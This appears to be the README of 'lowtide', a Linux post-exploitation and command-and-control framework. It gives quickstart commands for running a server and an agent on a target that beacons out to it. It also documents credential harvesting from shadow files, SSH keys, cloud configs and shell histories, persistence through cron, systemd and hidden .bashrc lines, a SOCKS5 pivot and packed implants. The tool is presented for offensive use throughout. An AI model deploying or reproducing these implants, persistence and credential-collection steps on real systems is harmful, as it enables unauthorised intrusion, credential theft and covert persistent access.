<div align="center">
  <img src="assets/banner-dark.svg" alt="lowtide" width="100%">
</div>

<br>

**lowtide** is a compact Linux post-exploitation framework. One Go binary is server, agent and operator console at once: beacon over sealed HTTP long-poll, task modules, file transfer, persistence, recon, credential collection and a SOCKS5 pivot. No third-party libraries, no runtime dependencies.

[Português](README.pt-BR.md)

---

## Quickstart

```bash
# 1. build
go build -o lowtide .
# or: make build

# 2. master key (keep it secret, never commit it)
./lowtide genkey --out lowtide.key

# 3. server
./lowtide server --listen 127.0.0.1:8433 --key lowtide.key --audit audit.jsonl

# 4. agent on the target (copy the binary and the key file)
./lowtide agent --server http://10.0.0.5:8433 --key lowtide.key

# 5. operator console
./lowtide op --server http://127.0.0.1:8433 --key lowtide.key
```

```
lowtide> agents
  # ID                 HOST                 USER     OS/ARCH       LAST      STATE  Q
 1  web01-4f2a         web01                www-data linux/amd64   2s        online 0

lowtide> use 1
selected web01-4f2a (web01 www-data@linux/amd64)

lowtide[web01]> run id; uname -sr
uid=1000(www-data) gid=1000(www-data) groups=1000(www-data)
Linux 6.12.121-amd64
```

---

## Architecture

```
                      ┌─────────────────────────────────────────────┐
                      │              lowtide server                 │
  operator console ──►│  /v1/op/*    agents registry, task queue,   │
  (sealed, optional   │              result waiters, tunnel mux     │
   bearer token)      │  /v1/agent/* beacon long-poll, tunnel I/O   │
                      └───────────────────┬─────────────────────────┘
                                          │ HTTP(S), AES-256-GCM sealed bodies
                        ┌─────────────────┴──────────────────┐
                        ▼                                    ▼
                 agent A (beacon/20s)                 agent B (beacon/20s)
                 tasks in goroutines                  files, recon, persist
                 tunnel broker ◄──► socks5 proxy      tunnel broker
```

| Component | Role | Talks to |
|-----------|------|----------|
| `lowtide server` | agent registry, task queue, result waiters, tunnel multiplexer, JSONL audit | agents and operator |
| `lowtide agent` | long-poll cycle, task dispatch, modules, tunnel broker | server only (outbound) |
| `lowtide op` | REPL, encrypted API client, local SOCKS5 listener | server only |
| `lowtide pack` | builds an agent with server URL and key embedded | — |
| `lowtide genkey` | writes a 32-byte master key (hex, mode 0600) | — |

The agent never listens. It holds one outbound HTTP request open (`POST /v1/agent/beacon`, default 20 s); the server returns the moment a task is queued, so command latency is one round-trip, not one beacon interval. Finished task results ride the next request. Tunnels reuse the same sealed HTTP channel with two long-poll endpoints.

---

## Console commands

| Command | Effect |
|---------|--------|
| `agents` | list registered agents with last-seen state and queued tasks |
| `use <id\|#n>` | select an agent by id prefix or list index |
| `info` | selected agent details |
| `run <cmd>` | `/bin/sh -c` on the agent (60 s default, output capped at 1 MiB per stream) |
| `sysinfo` | kernel, os-release, memory, uptime, interfaces, default route, listen sockets |
| `ps [filter]` | `/proc` process list, optional substring filter |
| `ls <path>` | ls-style listing with mtime and symlink targets |
| `cat <path>` | text file; binary content is flagged, base64 kept in result data |
| `get <remote> [local]` | download with sha256 verification (32 MiB cap) |
| `put <local> <remote>` | atomic upload via temp file + rename (`--mode 0755`) |
| `rm [-r] <path>` | remove file or tree |
| `recon` | uid, sudo rights, SUID/SGID, file caps, cron, writable paths, ssh files, env secrets |
| `creds` | env secrets, `/etc/shadow`, ssh keys, cloud configs, netrc, git/docker/kube configs, shell histories |
| `persist <install\|remove\|status>` | `--method cron\|systemd\|bashrc --name NAME` |
| `socks <port> \| socks stop` | local SOCKS5 proxy bound to 127.0.0.1 through the selected agent |
| `sleep <dur>` | change the agent's long-poll hold time |
| `kill` | agent exits after flushing its final result |
| `exit` | leave the console |

---

## Task modules

| Type | Args | Returns |
|------|------|---------|
| `exec` | `cmd`, `timeout` | stdout, stderr, exit code in `data.exit` |
| `sysinfo` | — | formatted system summary |
| `ps` | — | process table |
| `ls` | `path` | listing + structured entries |
| `cat` | `path`, `max` (2 MiB default) | text or base64 |
| `get` | `path`, `max` (32 MiB cap) | base64 + size + sha256 |
| `put` | `path`, `data` (base64), `mode`, `name` | bytes written + sha256 |
| `rm` | `path`, `recursive` | — |
| `recon` | — | text triage report |
| `creds` | — | text artifact dump (256 KiB output cap, 8 KiB per file) |
| `persist` | `op` (`install`/`remove`/`status`), `method`, `name` | artifact status lines |
| `sleep` | `duration` | new wait value |
| `kill` | — | agent terminates |
| `tunnel_open` | internal (`tunnel_id`, `host`, `port`) | dials target and starts broker goroutines |

Limits baked into the modules: exec truncates each stream at 1 MiB, `get`/`put` carry at most 32 MiB per task, `creds` stops at 256 KiB total, SUID/capability scanning walks `/bin /sbin /usr/bin /usr/sbin /usr/local/{bin,sbin} /opt /snap/bin` three levels deep.

---

## Wire protocol

Every HTTP body is a JSON envelope:

```json
{ "v": "0.1.0", "n": "<base64 12-byte nonce>", "d": "<base64 ciphertext+tag>" }
```

- Cipher: AES-256-GCM.
- Keys: three directional keys per master key, derived with HMAC-SHA256 and used as `lowtide/a2s` (agent to server), `lowtide/s2a` (server to agent), `lowtide/op` (operator to server). The label is also the GCM additional data, so a ciphertext sealed for one direction does not open in another.
- Nonces: fresh random per message.
- Master key: 32 random bytes, stored as 64 hex characters (comments and blank lines ignored).

| Endpoint | Method | Sealed body | Long-poll |
|----------|--------|-------------|-----------|
| `/healthz` | GET | — | no |
| `/v1/agent/beacon` | POST | beacon + results → tasks | up to `wait` (20 s) |
| `/v1/agent/tunnel/up` | POST | tunnel frame → ack | no |
| `/v1/agent/tunnel/down` | POST | tunnel poll → frame | up to `wait` (20 s) |
| `/v1/op/agents` | POST | agent summaries | no |
| `/v1/op/task` | POST | queue task → task id | no |
| `/v1/op/result` | POST | await result | up to `wait` (60 s) |
| `/v1/op/tunnel/open` | POST | create tunnel, queue dial | no |
| `/v1/op/tunnel/send` | POST | frame toward agent | no |
| `/v1/op/tunnel/recv` | POST | frame from agent | up to `wait` (25 s) |
| `/v1/op/tunnel/close` | POST | tear down tunnel | no |

Operator endpoints accept `Authorization: Bearer <token>` when the server runs with `--token` (or `LOWTIDE_TOKEN`). Agents authenticate purely by the sealed body. TLS is available with `--tls-cert` / `--tls-key` on the server and `--insecure` on agent and operator for self-signed certificates.

Audit trail (`--audit file.jsonl`) appends one JSON object per event: `agent_new`, `task`, `result`, `tunnel_open`, `auth_fail`.

---

## Persistence

`persist install --method <m> --name <n>` copies the running agent binary to `/usr/lib/<n>/<n>` (root) or `~/.local/share/<n>/<n>` (user), writes the key next to it as `<n>.key` (0600) and registers a launcher:

| Method | Root | Unprivileged user |
|--------|------|-------------------|
| `cron` | `/etc/cron.d/<n>` with `@reboot root ...` | `crontab -` line `@reboot ... #lt:<n>` |
| `systemd` | `/etc/systemd/system/<n>.service`, `systemctl enable --now` | `~/.config/systemd/user/<n>.service`, `systemctl --user enable --now` |
| `bashrc` | line in `~/.bashrc`: `( setsid ... & ) #lt:<n>` | same |

Every artifact carries the marker `#lt:<name>`; `persist remove` deletes the unit/cron file or strips marked lines, stops/disables the unit, and removes the copied binary and key. `persist status` reports which pieces are present.

---

## Pivot (SOCKS5)

```
curl --socks5-hostname 127.0.0.1:1080 http://10.10.0.20:8080/secret
        │
        ▼
 operator: 127.0.0.1:1080 SOCKS5  ── POST /v1/op/tunnel/{open,send,recv} ──► server
                                                                               │ beacon task tunnel_open
                                                                               ▼
                                                        agent dials 10.10.0.20:8080
                                                        read/write chunks via /v1/agent/tunnel/{up,down}
```

`socks <port>` starts a local listener bound to 127.0.0.1, accepts SOCKS5 CONNECT (no auth, IPv4/domain/IPv6), opens a server tunnel for the requested host:port and pumps 32 KiB chunks in both directions. `socks stop` closes every proxy started in that session, and exiting the console does the same. One tunnel exists per SOCKS5 connection.

---

## Packed implants

```bash
./lowtide pack --server https://10.0.0.5:8433 --key lowtide.key -o agent.bin
```

`pack` rebuilds the binary with `main.embedServer` and `main.embedKey` set via `-ldflags`. The resulting file starts an agent when executed with no arguments; flags still override the embedded values. The key is embedded in the binary, so treat that binary as a credential.

---

## Security model

- Confidentiality and integrity of every request and response rest on the pre-shared 32-byte key. Anyone who holds the key can speak the protocol; there is no per-agent credential.
- Operator API protection outside the key: bind to 127.0.0.1 (default), use `--token` for a bearer check, and optionally TLS. The token comparison is constant-time.
- No forward secrecy. No key rotation. Re-pack or restart with a new key to rotate.
- Server state (agents, pending tasks, results, tunnels) lives in memory. After a restart, agents re-register on their next beacon; queued tasks and results in flight are lost.
- Replay of captured envelopes is not prevented; GCM authenticates content and direction, not freshness.
- Results are kept in memory until collected by one waiter (or dropped when the waiter times out). One operator at a time is assumed.

---

## Limits

- **Linux only.** Modules read `/proc`, use `syscall.Getxattr`, `syscall.Uname` and POSIX paths.
- **No interactive TTY.** `run` is one stateless `/bin/sh -c` per task; there is no PTY session, job control or streaming output. Output arrives when the command finishes or its timeout expires.
- **Long-poll cadence.** `run` latency is one round-trip while the beacon request is held. A `sleep` task raises the hold time; a very short hold means more requests.
- **Transfers are whole-file per task** and capped at 32 MiB in both directions. No chunked resume.
- **`recon`, `creds`, `sysinfo` are best-effort text parsers** of `/proc`, `/etc` and home directories; unreadable files are reported, not forced.
- **Persistence activation** for `systemd` depends on a live systemd on the target; if `systemctl enable --now` fails the unit file remains in place and the error is shown. The copied binary and key are visible on disk.
- **SOCKS5 supports CONNECT only** (no BIND, no UDP associate, no authentication negotiation). Each chunk is one HTTP request, so bulk throughput is request-bound.
- **Packing requires Go on the build host** and embeds the key in the artifact.

---

## Repository layout

```
main.go                    CLI: genkey, server, agent, op, pack
internal/proto/proto.go    envelope sealing, directional keys, message types
internal/server/server.go  HTTP handlers, agent registry, queue, tunnels, audit
internal/agent/agent.go    beacon loop, task dispatch
internal/agent/exec.go     shell execution with capped buffers
internal/agent/files.go    ls, cat, get, put, rm
internal/agent/sysinfo.go  uname, os-release, memory, interfaces, sockets, ps
internal/agent/recon.go    privilege and exposure triage, credential collection
internal/agent/persist.go  cron, systemd, bashrc launchers
internal/agent/tunnel.go   tunnel broker goroutines
internal/op/op.go          encrypted operator API client
internal/op/repl.go        operator console
internal/op/socks.go       local SOCKS5 listener
assets/banner-dark.svg     README header
```

Build with `make build` (host) or `make cross` (static linux/amd64 + linux/arm64 in `dist/`). Requires Go 1.22+. `make vet` runs `go vet ./...`.

---

## License

MIT
